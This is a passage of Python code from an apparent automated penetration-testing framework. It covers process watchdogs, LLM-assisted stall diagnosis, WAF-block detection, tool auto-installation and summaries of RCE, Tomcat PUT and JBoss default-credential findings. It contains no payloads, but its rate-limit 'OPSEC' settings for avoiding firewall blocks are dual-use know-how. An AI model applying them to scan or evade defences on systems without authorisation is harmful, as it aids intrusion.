                    f"{self._last_syn_sent} SYN_SENT / 0 ESTABLISHED for ~{blocked_secs}s "
                    f"(WAF/firewall null-route, e.g. Palo Alto fixed-time block). Aborting "
                    f"phase; remaining coverage is UNRELIABLE — a blocked host returns "
                    f"false-negative 0-findings, NOT a clean target.\033[0m",
                    flush=True,
                )
                _mark_degraded(
                    self.phase,
                    f"TARGET BLOCKED US — {self._last_syn_sent} SYN_SENT with 0 ESTABLISHED for "
                    f"~{blocked_secs}s (firewall/WAF IP-block, likely a fixed-duration threat-"
                    f"prevention null-route triggered by a payload). This phase and any later "
                    f"phases are UNRELIABLE; re-run after the block window at a slower / non-"
                    f"destructive rate. Do NOT read '0 findings' here as a clean target.")
                self._kill_proc()
                self.killed = True
                self.blocked = True
                break

            # Early-warning diagnosis only when the process looks truly idle.
            if stale_count == self.diag_at and _brain and _brain.enabled:
                diag_secs = stale_count * self.interval
                if mode == "idle":
                    print(
                        f"\033[0;35m\033[1m[Watchdog/{self.phase}] "
                        f"EARLY WARNING — {diag_secs}s no output. Asking brain to diagnose...\033[0m",
                        flush=True,
                    )
                    diag_result = _brain.watchdog_diagnose(
                        self.phase, self.proc.pid, diag_secs,
                        self.watch_file, current_size,
                        meta={
                            "command": self.command,
                            "effective_path": self.effective_path,
                            "descendants": proc_summary,
                            "last_growth_age": growth_age,
                            "last_activity_age": (
                                int(time.time() - self._last_activity_at)
                                if self._last_activity_at is not None else None
                            ),
                            "mode": mode,
                            "recent_files": changed_files,
                        }
                    )
                    # v9.22.1 — Active Brain Supervisor Integration
                    # Parse brain assessment and adapt timeouts dynamically
                    if diag_result:
                        assessment = "uncertain"
                        for diag_line in diag_result.splitlines():
                            if diag_line.startswith("ASSESSMENT:"):
                                val = diag_line.split(":", 1)[1].strip().lower()
                                if any(x in val for x in ("likely-stuck", "misconfigured")):
                                    assessment = "stuck"
                                elif any(x in val for x in ("likely-slow", "healthy-but-quiet")):
                                    assessment = "slow"
                                break
                        
                        if assessment == "stuck":
                            # audit-fix (finding 4): the brain diagnose call above can
                            # block for minutes; re-check liveness/stop before killing so
                            # we don't SIGKILL a process that finished (and whose pgid the
                            # OS may have recycled) during that window.
                            if self._stop_evt.is_set() or self.proc.poll() is not None:
                                break
                            print(
                                f"\033[0;31m\033[1m[Watchdog/{self.phase}] Brain assessment: STUCK or MISCONFIGURED. "
                                f"Triggering early SIGKILL to prevent resource exhaustion...\033[0m",
                                flush=True,
                            )
                            _brain.watchdog_kill(self.phase, self.proc.pid, diag_secs)
                            self._kill_proc()
                            self.killed = True
                            break
                        elif assessment == "slow":
                            extended_stale = self.max_stale * 2
                            print(
                                f"\033[0;32m\033[1m[Watchdog/{self.phase}] Brain assessment: HEALTHY-BUT-SLOW. "
                                f"Dynamically extending max_stale from {self.max_stale} to {extended_stale} checks...\033[0m",
                                flush=True,
                            )
                            self.max_stale = extended_stale
                else:
                    print(
                        f"\033[0;36m[Watchdog/{self.phase}] {diag_secs}s without new bytes, "
                        f"but process still looks {mode}; delaying brain diagnosis.\033[0m",
                        flush=True,
                    )

            if stale_count >= self.max_stale:
                # audit-fix (finding 4): re-check liveness/stop just before killing.
                # The brain diagnose/kill notification below may block; if the
                # process exited or stop was signalled in the meantime, bail out
                # without killpg-ing a possibly-recycled pgid.
                if self._stop_evt.is_set() or self.proc.poll() is not None:
                    break
                stale_secs = stale_count * self.interval
                print(
                    f"\033[0;31m\033[1m[Watchdog/{self.phase}] STUCK "
                    f"({stale_secs}s idle) — killing PID {self.proc.pid}\033[0m",
                    flush=True,
                )
                if _brain and _brain.enabled:
                    _brain.watchdog_kill(self.phase, self.proc.pid, stale_secs)
                self._kill_proc()
                break

            # Wait for next interval (interruptible)
            self._stop_evt.wait(self.interval)


def log(level: str, msg: str) -> None:
    colours = {"ok": GREEN, "err": RED, "warn": YELLOW, "info": CYAN, "crit": MAGENTA, "phase": BLUE}
    symbols = {"ok": "+", "err": "-", "warn": "!", "info": "*", "crit": "!!", "phase": "»"}
    ts = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
    print(f"{colours.get(level, '')}{BOLD}[{ts}] [{symbols.get(level, '*')}]{NC} {msg}")


def _tool_bin(name: str) -> str:
    """Return the binary path for a tool name from TOOL_REGISTRY."""
    for t_name, t_bin, _ in TOOL_REGISTRY:
        if t_name == name:
            if name in tool_resolution.PD_TOOLS:
                resolved, _ = tool_resolution.resolve(name, preferred=t_bin, gobin=GOBIN)
                return resolved or t_bin
            return t_bin
    return name


def _nuclei_rate_flags() -> str:
    """OPSEC rate caps appended to every nuclei invocation.

    nuclei's default concurrency (~25-50 sockets) is loud enough to trip a
    fixed-window WAF null-route on modest hosts. Observed 2026-12-08: a CMS
    template burst against the engagement target triggered the first
    TARGET BLOCKED of the engagement (transient ~6-minute null-route; the
    target self-recovered but every phase that ran inside the block window
    reported false negatives). Cap requests/sec and concurrency to
    low-and-slow defaults; override with VIK_NUCLEI_RATE / VIK_NUCLEI_CONC
    only for an explicitly authorized loud phase.

    Flag names are nuclei v3.x (`-rl, -rate-limit` / `-c, -concurrency`);
    `-rate` is ffuf/httpx naming and makes nuclei exit rc=2 ("flag provided
    but not defined") — caught live on v3.8.0, 2026-12-08.
    """
    rate = os.environ.get("VIK_NUCLEI_RATE", "10")
    conc = os.environ.get("VIK_NUCLEI_CONC", "5")
    return f" -rate-limit {rate} -c {conc}"


def _tool_install_hint(name: str) -> str | None:
    """Return the install hint/command for a tool name from TOOL_REGISTRY."""
    for t_name, _, t_hint in TOOL_REGISTRY:
        if t_name == name:
            return t_hint
    return None


def parse_skip_items(raw_items: list[str] | None) -> set[str]:
    """Parse repeated/comma-separated --skip values into a normalized set."""
    skips = set()
    for raw in raw_items or []:
        for part in raw.split(","):
            item = part.strip().lower().replace("-", "_")
            if not item:
                continue
            skips.add(item)
            aliased = SKIP_ALIASES.get(item)
            if aliased:
                skips.add(aliased)
    return skips


def skip_has(skips: set[str], *names: str) -> bool:
    """Return True if any normalized skip name/alias is present."""
    normalized = {SKIP_ALIASES.get(name.lower().replace("-", "_"), name.lower().replace("-", "_")) for name in names}
    return any(name in skips for name in normalized)


def _tool_env() -> dict:
    """Use the same healthy PD executables for Python phases and shell children."""
    return tool_resolution.runtime_env(gobin=GOBIN, python_bin=ACTIVE_PYTHON_BIN)


def _gowitness_install_command() -> str | None:
    """Install gowitness v3 from the official prebuilt binaries."""
    version = "3.1.1"
    system_name = platform.system().lower()
    machine = platform.machine().lower()
    suffix = None

    if system_name == "darwin" and machine == "arm64":
        suffix = "darwin-arm64"
    elif system_name == "darwin" and machine in {"x86_64", "amd64"}:
        suffix = "darwin-amd64"
    elif system_name == "linux" and machine in {"arm64", "aarch64"}:
        suffix = "linux-arm64"
    elif system_name == "linux" and machine in {"x86_64", "amd64"}:
        suffix = "linux-amd64"

    if not suffix:
        return None

    url = f"https://github.com/sensepost/gowitness/releases/download/{version}/gowitness-{version}-{suffix}"
    target = os.path.join(GOBIN, "gowitness")
    return f'mkdir -p "{GOBIN}" && curl -fsSL "{url}" -o "{target}" && chmod +x "{target}"'


def _tool_install_command(name: str) -> str | None:
    """Resolve an executable auto-install command for a tool, if known."""
    if name == "gowitness":
        return _gowitness_install_command()

    # lightpanda uses its own binary downloader — return sentinel so the
    # caller's lightpanda-specific branch can fire.
    if name == "lightpanda":
        return "see _install_lightpanda()"

    hint = _tool_install_hint(name)
    if not hint:
        return None

    executable_prefixes = (
        "go install ",
        "pip3 install ",
        "brew install ",
        "git clone ",
        "curl ",
        "mkdir -p ",
    )
    if hint.startswith(executable_prefixes):
        return hint
    return None


def auto_repair_tools(tool_names: list[str], include_system: bool = False) -> dict[str, list[str]]:
    """
    Attempt to install missing tools using known commands.
    By default only user-space installs are attempted; brew/pip tools require opt-in.
    """
    results = {"installed": [], "failed": [], "skipped": []}
    seen = set()

    for name in tool_names:
        if name in seen:
            continue
        seen.add(name)

        binary = _tool_bin(name)
        if _which(binary):
            results["installed"].append(name)
            continue

        cmd = _tool_install_command(name)
        if not cmd:
            results["skipped"].append(name)
            continue
        if name in AUTO_INSTALL_SYSTEM_TOOLS and not include_system:
            results["skipped"].append(name)
            continue

        # lightpanda has its own downloader — bypass shell runner
        if name == "lightpanda" and cmd.startswith("see "):
            if _install_lightpanda():
                results["installed"].append(name)
            else:
                results["failed"].append(name)
            continue

        log("info", f"Auto-installing {name}...")
        try:
            # Fork-safe (macOS Network.framework atfork SIGSEGV): posix_spawn, not Popen fork().
            # run_capture handles the timeout + killpg internally (timed_out / rc=-9).
            res = run_capture(cmd, shell=True, cwd=SCRIPT_DIR, env=_tool_env(),
                              merge_stderr=True, timeout=900)
            if res["timed_out"]:
                log("warn", f"Auto-install timed out for {name}")
                results["failed"].append(name)
                continue
            result = type("R", (), {"returncode": res["returncode"], "stdout": res["stdout"], "stderr": ""})()
        except Exception as exc:
            log("warn", f"Auto-install error for {name}: {exc}")
            results["failed"].append(name)
            continue

        if result.returncode == 0 and _which(binary):
            log("ok", f"{name} installed")
            results["installed"].append(name)
            continue

        err = (result.stderr or result.stdout or "").strip().splitlines()
        detail = err[-1][:180] if err else "unknown error"
        log("warn", f"{name} install failed: {detail}")
        results["failed"].append(name)

    return results


def _dir_file_count(path: str) -> int:
    if not os.path.isdir(path):
        return 0
    total = 0
    for _, _, files in os.walk(path):
        total += len(files)
    return total


def _structured_finding_count(path: str) -> int:
    """Count unique classified findings, never metadata keys or raw lines.

    Reuse the report's supported artifact parsers and proof gates. Informational
    context/model claims and explicitly unconfirmed leads are not findings for
    the Brain summary. Recognized posture observations remain findings, without
    claiming that a vulnerability was exploited. Unknown artifacts stay raw
    candidates; there is deliberately no generic JSON/line-count fallback.
    """
    if not os.path.isdir(path):
        return 0
    from reporter import load_findings, _apply_verification_gating
    from finding_schema import VerificationMethod

    classified = []
    for finding in _apply_verification_gating(load_findings(path)):
        title = str(finding.get("title") or "").strip().lower()
        detail = str(finding.get("detail") or "")
        raw = str(finding.get("raw") or "").lstrip().upper()
        method = str(finding.get("verification_method") or "").strip().lower()
        posture = finding.get("finding_kind") == "posture" and method == "configuration_observed"
        if (finding.get("_unconfirmed_lead") or title.startswith("unconfirmed ")
                or raw.startswith(("[MODEL CLAIM", "[UNVERIFIED]", "[UNCONFIRMED]", "[NOT-CONFIRMED]"))
                or (finding.get("vtype") == "nuclei_finding" and "[UNCONFIRMED " in detail)
                or (method and not posture and VerificationMethod.from_string(method) == VerificationMethod.UNVERIFIED)):
            continue
        # The shared report collection already suppresses exact duplicates
        # while preserving distinct proof/observations at one endpoint.
        classified.append(finding)
    return len(classified)


def _artifact_summary(artifacts: dict[str, str] | None = None) -> str:
    if not artifacts:
        return "(no artifacts provided)"

    lines = []
    for label, path in artifacts.items():
        if os.path.isfile(path):
            lines.append(
                f"{label}: file {os.path.basename(path)} | lines={_line_count(path)} | bytes={os.path.getsize(path)}"
            )
        elif os.path.isdir(path):
            if label == "rce":
                lines.append(_rce_artifact_summary(path))
                continue
            if label == "upload":
                lines.append(_upload_artifact_summary(path))
                continue
            if label == "findings":
                # Classification errors must not become either a raw-line
                # vulnerability count or an authoritative clean-zero result.
                try:
                    count = str(_structured_finding_count(path))
                except Exception:
                    count = "unavailable (report parser failed)"
                lines.append(
                    f"{label}: dir {path} | classified_findings={count} "
                    f"| files={_dir_file_count(path)} (includes metadata/raw candidates, not findings)"
                )
                continue
            lines.append(f"{label}: dir {path} | files={_dir_file_count(path)}")
        else:
            lines.append(f"{label}: missing ({path})")
    return "\n".join(lines)


def _rce_artifact_summary(path: str) -> str:
    files = _dir_file_count(path)
    nuclei_hits = 0
    oob_callbacks = 0
    put_allowed_hosts: list[str] = []
    put_upload_hosts: list[str] = []
    rce_confirmed_targets: list[str] = []
    jboss_exposed_targets: list[str] = []
    jboss_default_cred_targets: list[str] = []

    def _unique_append(items: list[str], value: str) -> None:
        if value and value not in items:
            items.append(value)

    def _target_from_evidence_file(fname: str) -> str:
        fpath = os.path.join(path, fname)
        try:
            with open(fpath, errors="ignore") as handle:
                for raw in handle:
                    if raw.startswith("TARGET:"):
                        return raw.split(":", 1)[1].strip()
        except OSError:
            pass
        return fname

    nuclei_rce = os.path.join(path, "nuclei_rce.txt")
    if os.path.isfile(nuclei_rce):
        nuclei_hits += _line_count(nuclei_rce)
    nuclei_tomcat = os.path.join(path, "nuclei_tomcat_cve.txt")
    if os.path.isfile(nuclei_tomcat):
        nuclei_hits += _line_count(nuclei_tomcat)
    interactsh_log = os.path.join(path, "interactsh_log.jsonl")
    if os.path.isfile(interactsh_log):
        oob_callbacks = _line_count(interactsh_log)

    tomcat_rce = os.path.join(path, "tomcat_put_rce.txt")
    if os.path.isfile(tomcat_rce):
        current_options_host = ""
        current_put_host = ""
        try:
            with open(tomcat_rce, errors="ignore") as handle:
                for raw in handle:
                    line = raw.strip()
                    if line.startswith("## OPTIONS "):
                        current_options_host = line[len("## OPTIONS "):].rstrip("/").strip()
                        continue
                    if line.lower().startswith("allow:") and "put" in line.lower() and current_options_host:
                        _unique_append(put_allowed_hosts, current_options_host)
                        continue
                    if line.startswith("## PUT "):
                        current_put_host = line[len("## PUT "):].strip()
                        if "/" in current_put_host.rsplit("/", 1)[-1]:
                            current_put_host = current_put_host
                        continue
                    if line in {"201", "204"} and current_put_host:
                        _unique_append(put_upload_hosts, current_put_host.rsplit("/", 1)[0])
        except OSError:
            pass

    for fname in sorted(os.listdir(path)):
        if fname.startswith("RCE_CONFIRMED"):
            _unique_append(rce_confirmed_targets, _target_from_evidence_file(fname))
        elif fname.startswith("JBOSS_EXPOSED"):
            _unique_append(jboss_exposed_targets, _target_from_evidence_file(fname))
        elif fname.startswith("JBOSS_DEFAULTCREDS"):
            _unique_append(jboss_default_cred_targets, _target_from_evidence_file(fname))

    parts = [
        f"rce: dir {path} | files={files}",
        f"confirmed_rce={len(rce_confirmed_targets)}",
        f"nuclei_hits={nuclei_hits}",
        f"oob_callbacks={oob_callbacks}",
        f"put_allowed={len(put_allowed_hosts)}",
        f"put_uploads={len(put_upload_hosts)}",
        f"jboss_exposed={len(jboss_exposed_targets)}",
        f"jboss_default_creds={len(jboss_default_cred_targets)}",
    ]
    lines = [" | ".join(parts)]
    if put_allowed_hosts:
        lines.append("tomcat_put_candidates: " + ", ".join(put_allowed_hosts[:5]))
    if rce_confirmed_targets:
        lines.append("confirmed_rce_targets: " + ", ".join(rce_confirmed_targets[:5]))
    if jboss_exposed_targets:
        lines.append("jboss_exposed_targets: " + ", ".join(jboss_exposed_targets[:5]))
    if jboss_default_cred_targets:
        lines.append("jboss_default_cred_targets: " + ", ".join(jboss_default_cred_targets[:5]))
    return "\n".join(lines)


def _upload_artifact_summary(path: str) -> str:
    files = _dir_file_count(path)
    candidates = os.path.join(path, "upload_candidates.tsv")
    probes = os.path.join(path, "probe_results.txt")
    candidate_count = _line_count(candidates) if os.path.isfile(candidates) else 0
    probe_count = _line_count(probes) if os.path.isfile(probes) else 0
    strong_lines: list[str] = []
    top_urls: list[str] = []
    if os.path.isfile(probes):
        try:
            with open(probes, errors="ignore") as handle:
                for raw in handle:
                    line = raw.strip()
                    if not line:
                        continue
                    if "hints=" in line and "| hints=none |" not in line:
                        strong_lines.append(line)
        except OSError:
            pass
    if os.path.isfile(candidates):
        try:
            with open(candidates, errors="ignore") as handle:
                for raw in handle:
                    parts = raw.rstrip("\n").split("\t")
                    if len(parts) >= 2 and parts[1] not in top_urls:
                        top_urls.append(parts[1])
                    if len(top_urls) >= 5:
                        break
        except OSError:
            pass
    parts = [
        f"upload: dir {path} | files={files}",
        f"candidates={candidate_count}",
        f"probed={probe_count}",
        f"strong_signals={len(strong_lines)}",
    ]
    lines = [" | ".join(parts)]
    if top_urls:
        lines.append("upload_candidates: " + ", ".join(top_urls))
    if strong_lines:
        lines.append("upload_probe_signals: " + " || ".join(strong_lines[:3]))
    return "\n".join(lines)


def _brain_phase_complete(phase: str, success: bool, detail: str = "", artifacts: dict[str, str] | None = None) -> None:
    if not (_brain and _brain.enabled):
        return
    summary_parts = []
    if detail:
        summary_parts.append(detail)
    artifact_text = _artifact_summary(artifacts)
    if artifact_text:
        summary_parts.append("Artifacts:\n" + artifact_text)
    _brain.phase_complete(phase, success, "\n\n".join(summary_parts))


# Fork-safe process spawner (macOS Network.framework atfork SIGSEGV fix, v10.3.3).
# Canonical implementation now lives in procutil.py so brain_scanner shares the EXACT
# same launcher (its exploit commands were still fork()+exec and SIGSEGV'd on macOS).
from procutil import _POSIX_SPAWN_OK, _PosixSpawnProc, _fork_safe_spawn as _procutil_spawn, run_capture, _terminate_group  # noqa: E402,F401
import phase_manifest  # noqa: E402
import environment_readiness  # noqa: E402
import session_tool_cache  # noqa: E402


# ── P1 process-wide interrupt safety net ──────────────────────────────────────
# Every child is launched setsid-detached, so a Ctrl-C / SIGTERM that lands OUTSIDE
# a launcher's blocking wait (between phases, in post-processing) would orphan a live
# scanner tree. We register each spawned proc and tear every live group down from the
# signal/atexit handlers installed in __main__. _fork_safe_spawn wraps procutil's so
# no call site changes.
_ACTIVE_PROCS: list = []
_LAST_FINDINGS_DIR: str | None = None


def _proc_alive(proc) -> bool:
    try:
        return proc is not None and proc.poll() is None
    except Exception:
        return False


def _fork_safe_spawn(*args, **kwargs):
    proc = _procutil_spawn(*args, **kwargs)
    try:
        # prune finished children so the registry stays ~ the live set, then track this one
        from procutil import _owned_group_alive
        _ACTIVE_PROCS[:] = [p for p in _ACTIVE_PROCS if _owned_group_alive(p)]
        _ACTIVE_PROCS.append(proc)
    except Exception:
        pass
    return proc


def _terminate_all_active_groups() -> None:
    """Tear down registered owned groups, including surviving descendants
    whose leaders exited before an interrupt landed outside a launcher."""
    for proc in list(_ACTIVE_PROCS):
        _terminate_group(proc)
    _ACTIVE_PROCS.clear()



def _bind_session_tool_cache(domain: str, session_dir: str) -> None:
    """Remember session for the opt-in tool cache. No disk write unless later enabled."""
    try:
        parts = (domain or "").split(".")
        if len(parts) == 4 and all(p.isdigit() and 0 <= int(p) <= 255 for p in parts):
            session_tool_cache.bind_session(domain, session_dir, scope_ips=[domain])
        else:
            session_tool_cache.bind_session(
                domain, session_dir,
                scope_domains=[domain, f"*.{domain}"] if domain else None,
            )
    except Exception:
        pass


def _session_cache_lookup(invocation, watch_file=None):
    try:
        return session_tool_cache.lookup_for_runner(invocation, watch_file=watch_file)
    except Exception:
        return None


def _session_cache_store(invocation, ok, output, watch_file=None):
    try:
        session_tool_cache.store_for_runner(invocation, ok, output, watch_file=watch_file)
    except Exception:
        return None


def run_cmd(
    cmd: str,
    cwd: str = None,
    timeout: int = 600,
    watch_file: str = None,
    watch_phase: str = None,
    watch_interval: int = WATCHDOG_INTERVAL,
    watch_max_stale: int = WATCHDOG_MAX_IDLE,
    pty_stdin: bool = False,
) -> tuple[bool, str]:
    cached = _session_cache_lookup(cmd, watch_file=watch_file)
    if cached is not None:
        return cached
    proc = None
    started_at = datetime.now().astimezone()
    try:
        if watch_file is not None:
            label = watch_phase or "COMMAND"
            started_label = started_at.strftime("%Y-%m-%d %H:%M:%S")
            env = _tool_env()

            # Fork-safe launch: posix_spawn avoids macOS Network.framework atfork
            # SIGSEGV that killed SQLMAP/CVE HUNT/REPORTS at 0.0s (see _PosixSpawnProc).
            # pty_stdin gives the child a tty on fd 0 (sqlmap -r needs it; see below).
            # A successful tee must not hide a failed assessment producer.
            # Use argv-mode Bash so pipefail is explicit and cannot depend on
            # the login shell. Do not enable errexit or change optional probes.
            proc = _fork_safe_spawn(
                ["/bin/bash", "-o", "pipefail", "-c", cmd],
                env=env, cwd=cwd, capture=True, shell=False, pty_stdin=pty_stdin,
            )
            log("info", f"START {label}: PID {proc.pid} @ {started_label}")
            log("info", f"Command: {cmd}")

            watchdog = ProcessWatchdog(
                proc, watch_file, phase=label,
                interval=watch_interval, max_stale=watch_max_stale,
                command=cmd, effective_path=env.get("PATH", ""),
            )

            timed_out = False
            stdout = ""
            stderr = ""
            chunks: list[bytes] = []
            try:
                import select as _select
                deadline = time.time() + timeout
                fd = proc.stdout.fileno() if proc.stdout else None
                while True:
                    remaining = deadline - time.time()
                    if remaining <= 0:
                        raise subprocess.TimeoutExpired(cmd, timeout)
                    if fd is not None:
                        ready, _, _ = _select.select([fd], [], [], min(0.5, remaining))
                        if ready:
                            # os.read returns whatever is available (<=65536) the moment
                            # the fd is ready — unlike TextIOWrapper.read(n), which can
                            # block until n chars or EOF and so overrun the deadline.
                            data = os.read(fd, 65536)
                            if data:
                                chunks.append(data)
                                continue  # keep draining before re-checking exit
                            # EOF: the write end is closed. A closed fd stays
                            # select-ready forever, so stop watching it (otherwise the
                            # loop busy-spins when the child closed stdout but kept
                            # running). The process itself may still be alive.
                            fd = None
                    else:
                        # Nothing left to read but process still running — poll its exit
                        # on a short sleep instead of busy-spinning.
                        time.sleep(min(0.1, max(0.0, remaining)))
                    if proc.poll() is not None:
                        # Process exited; drain any buffered tail still in the pipe, but
                        # never block past the deadline.
                        while fd is not None and time.time() < deadline:
                            ready, _, _ = _select.select([fd], [], [], 0.1)
                            if not ready:
                                break
                            data = os.read(fd, 65536)
                            if not data:
                                break
                            chunks.append(data)
                        break
                stdout = b"".join(chunks).decode("utf-8", "replace")
            except subprocess.TimeoutExpired:
                timed_out = True
                log("warn", f"{label}: timeout after {timeout}s — killing PID {proc.pid}")
                # Coverage-honesty (audit-fix): record the truncation so a
                # timed-out phase isn't rendered as full coverage.
                _mark_degraded(watch_phase or "subprocess",
                               f"wall-clock timeout after {timeout}s — partial coverage")
                try:
                    os.killpg(os.getpgid(proc.pid), signal.SIGKILL)
                except Exception:
                    proc.kill()
                try:
                    proc.wait(timeout=10)  # reap the killed tree; don't hang
                except Exception:
                    pass
                stdout = b"".join(chunks).decode("utf-8", "replace")
            except KeyboardInterrupt:
                log("warn", f"ABORTED {label}: SIGINT — killing PID {proc.pid} and its process group")
                _mark_aborted(watch_phase or "subprocess",
                              "user interrupt (SIGINT) — phase aborted, coverage partial/none")
                _terminate_group(proc, phase=label)
                _record_phase_manifest(
                    watch_phase or "COMMAND", cmd, -signal.SIGINT, False, watch_file,
                    started_at=started_at, finished_at=datetime.now().astimezone(),
                )
                raise
            finally:
                watchdog.stop()
                # Surface a watchdog SIGKILL (stuck/no-progress) as degraded —
                # .killed was previously write-only.
                if (not timed_out and getattr(watchdog, "killed", False)
                        and not getattr(watchdog, "blocked", False)):
                    # (a block-kill already recorded a distinct "TARGET BLOCKED" degradation;
                    # don't double-mark it as a generic stuck/no-progress kill.)
                    _mark_degraded(watch_phase or "subprocess",
                                   "watchdog SIGKILL (stuck/no progress) — partial coverage")
                # v-next fix (2026-12-08): if the watchdog just recorded TARGET
                # BLOCKED, wait for the WAF/firewall null-route to lift BEFORE the
                # next phase fires. Otherwise post-block phases (post_params
                # fetches, sqlmap preflight) burn retries against a dead IP and
                # report false-negative "unreachable / 0 findings" for the rest
                # of the run. Skipped on user interrupt so Ctrl-C stays responsive.
                if (getattr(watchdog, "blocked", False)
                        and sys.exc_info()[0] not in (KeyboardInterrupt, SystemExit)):
                    _wait_for_block_lift()

            finished_at = datetime.now().astimezone()
            duration = (finished_at - started_at).total_seconds()
            rc = proc.returncode if proc.returncode is not None else -1
            end_level = "ok" if rc == 0 else "warn"
            timeout_note = " (timed out)" if timed_out else ""
            log(end_level, f"END {label}: PID {proc.pid} rc={rc} duration={duration:.1f}s{timeout_note}")
            if rc != 0 and not timed_out:
                _mark_degraded(watch_phase or "COMMAND",
                               f"exited non-zero (rc={rc}) — partial/failed coverage")
            _record_phase_manifest(
                watch_phase or "COMMAND", cmd, rc, timed_out, watch_file,
                started_at=started_at, finished_at=finished_at,
            )
            _ok = rc == 0 and not timed_out
            _out = (stdout or "") + (stderr or "")
            _session_cache_store(cmd, _ok, _out, watch_file=watch_file)
            return _ok, _out

        proc = _fork_safe_spawn(cmd, env=_tool_env(), cwd=cwd, capture=True, shell=True,
                                pty_stdin=pty_stdin)
        try:
            stdout, _ = proc.communicate(timeout=timeout)
        except KeyboardInterrupt:
            _mark_aborted(watch_phase or "subprocess", "user interrupt (SIGINT) — phase aborted")
            _terminate_group(proc)
            raise
        except subprocess.TimeoutExpired:
            # Coverage-honesty (audit-fix): record the truncation. This path has
            # no watch_phase, so attribute it to the phase named by watch_phase
            # if set, else a generic "subprocess" marker.
            _mark_degraded(watch_phase or "subprocess",
                           f"wall-clock timeout after {timeout}s — partial coverage")
            try:
                os.killpg(os.getpgid(proc.pid), signal.SIGKILL)
            except Exception:
                proc.kill()
            proc.wait()
            return False, "Command timed out"
        _ok = proc.returncode == 0
        _out = stdout or ""
        _session_cache_store(cmd, _ok, _out, watch_file=watch_file)
        return _ok, _out
    except Exception as exc:
        if watch_file is not None:
            if proc is not None:
                _terminate_group(proc, phase=watch_phase or "COMMAND")
            _mark_degraded(watch_phase or "COMMAND", f"command failed before completion: {exc}")
            _record_phase_manifest(
                watch_phase or "COMMAND", cmd, 1, False, watch_file,
                started_at=started_at, finished_at=datetime.now().astimezone(),
            )
        return False, str(exc)


def run_cmd_args(
    args: list[str],
    cwd: str = None,
    timeout: int = 600,
) -> tuple[bool, str]:
    cached = _session_cache_lookup(args, watch_file=None)
    if cached is not None:
        return cached
    # Fork-safe launch (posix_spawn): avoids the macOS Network.framework atfork
    # SIGSEGV that fork()+exec triggers late in a run (see _PosixSpawnProc). stdout
    # and stderr are merged into one stream, matching the previous concatenation.
    proc = None
    try:
        proc = _fork_safe_spawn(list(args), env=_tool_env(), cwd=cwd,
                                capture=True, shell=False)
        try:
            out, _ = proc.communicate(timeout=timeout)
        except KeyboardInterrupt:
            _terminate_group(proc)
            raise
        except subprocess.TimeoutExpired:
            try:
                os.killpg(os.getpgid(proc.pid), signal.SIGKILL)
            except Exception:
                proc.kill()
            proc.wait()
            return False, "Command timed out"
        _ok = proc.returncode == 0
        _out = out or ""
        _session_cache_store(args, _ok, _out, watch_file=None)
        return _ok, _out
    except Exception as exc:
        if proc is not None:
            try:
                proc.kill()
            except Exception:
                pass
        return False, str(exc)


def run_live(cmd: str, timeout: int = 3600,
             watch_file: str = None, watch_phase: str = None,
             watch_interval: int = WATCHDOG_INTERVAL,
             watch_max_stale: int = WATCHDOG_MAX_IDLE) -> bool:
    """
    Run cmd in a subprocess, streaming output live.
    If watch_file is given, attach a ProcessWatchdog that kills the process
    if the file stops growing for watch_max_stale × watch_interval seconds.
    """
    try:
        label = watch_phase or "SUBPROCESS"
        started_at = datetime.now().astimezone()
        started_label = started_at.strftime("%Y-%m-%d %H:%M:%S")
        env = _tool_env()

        # Fork-safe launch (posix_spawn + setsid); see _PosixSpawnProc. setsid keeps
        # the child a group leader so the watchdog can killpg the whole tree.
        proc = _fork_safe_spawn(cmd, env=env, capture=False, shell=True)
        log("info", f"START {label}: PID {proc.pid} @ {started_label}")
        log("info", f"Command: {cmd}")

        watchdog = None
        if watch_file is not None:
            phase = watch_phase or "SUBPROCESS"
            watchdog = ProcessWatchdog(
                proc, watch_file, phase=phase,
                interval=watch_interval, max_stale=watch_max_stale,
                command=cmd, effective_path=env.get("PATH", ""),
            )

        timed_out = False
        try:
            proc.wait(timeout=timeout)
        except subprocess.TimeoutExpired:
            timed_out = True
            log("warn", f"{label}: timeout after {timeout}s — killing PID {proc.pid}")
            # Coverage-honesty (audit-fix): a wall-clock timeout means the phase
            # was truncated (partial coverage), not a clean run. Record it so the
            # reporter doesn't render a SIGKILLed/timed-out phase as full coverage.
            _mark_degraded(phase if watch_file is not None else (watch_phase or "subprocess"),
                           f"wall-clock timeout after {timeout}s — partial coverage")
            _mark_truncated_recon(watch_file, watch_phase)
            try:
                os.killpg(os.getpgid(proc.pid), signal.SIGKILL)
            except Exception:
                proc.kill()
            try:
                proc.wait(timeout=10)  # reap the killed child (no Popen GC to do it)
            except Exception:
                pass
        except KeyboardInterrupt:
            # Ctrl-C lands here (proc.wait blocking). The child is setsid-detached so it
            # never got the terminal SIGINT — we MUST tear its group down explicitly, or
            # the whole recon/scan tree orphans to launchd and keeps running.
            log("warn", f"ABORTED {label}: SIGINT — killing PID {proc.pid} and its process group")
            _mark_aborted(phase if watch_file is not None else (watch_phase or "subprocess"),
                          "user interrupt (SIGINT) — phase aborted, coverage partial/none")
            _mark_truncated_recon(watch_file, watch_phase)  # resume re-runs, never trusts partial
            _terminate_group(proc, phase=label)
            raise                                            # abort the run — never continue
        finally:
            if watchdog:
                watchdog.stop()
                # The watchdog SIGKILLs a stuck/no-progress child and sets
                # .killed; that flag was previously write-only. Surface it as a
                # degradation so a watchdog-truncated phase isn't silently clean.
                if (not timed_out and getattr(watchdog, "killed", False)
                        and not getattr(watchdog, "blocked", False)):
                    # (a block-kill already recorded a distinct "TARGET BLOCKED" degradation;
                    # don't double-mark it as a generic stuck/no-progress kill.)
                    _mark_degraded(watch_phase or "subprocess",
                                   "watchdog SIGKILL (stuck/no progress) — partial coverage")
                    _mark_truncated_recon(watch_file, watch_phase)
                # v-next fix (2026-12-08): wait out the null-route before the next
                # phase fires (same rationale as in run_cmd).
                if (getattr(watchdog, "blocked", False)
                        and sys.exc_info()[0] not in (KeyboardInterrupt, SystemExit)):
                    _wait_for_block_lift()

        finished_at = datetime.now().astimezone()
        duration = (finished_at - started_at).total_seconds()
        rc = proc.returncode if proc.returncode is not None else -1
        end_level = "ok" if rc == 0 else "warn"
        timeout_note = " (timed out)" if timed_out else ""
        log(end_level, f"END {label}: PID {proc.pid} rc={rc} duration={duration:.1f}s{timeout_note}")
        # Coverage-honesty (P1): a plain non-zero exit (a tool crash, scanner.sh rc!=0)
        # was previously NOT recorded — only timeout/SIGKILL were. Mark it degraded so the
        # phase can never render as a clean run, and persist a manifest record every time.
        _ph = watch_phase or "subprocess"
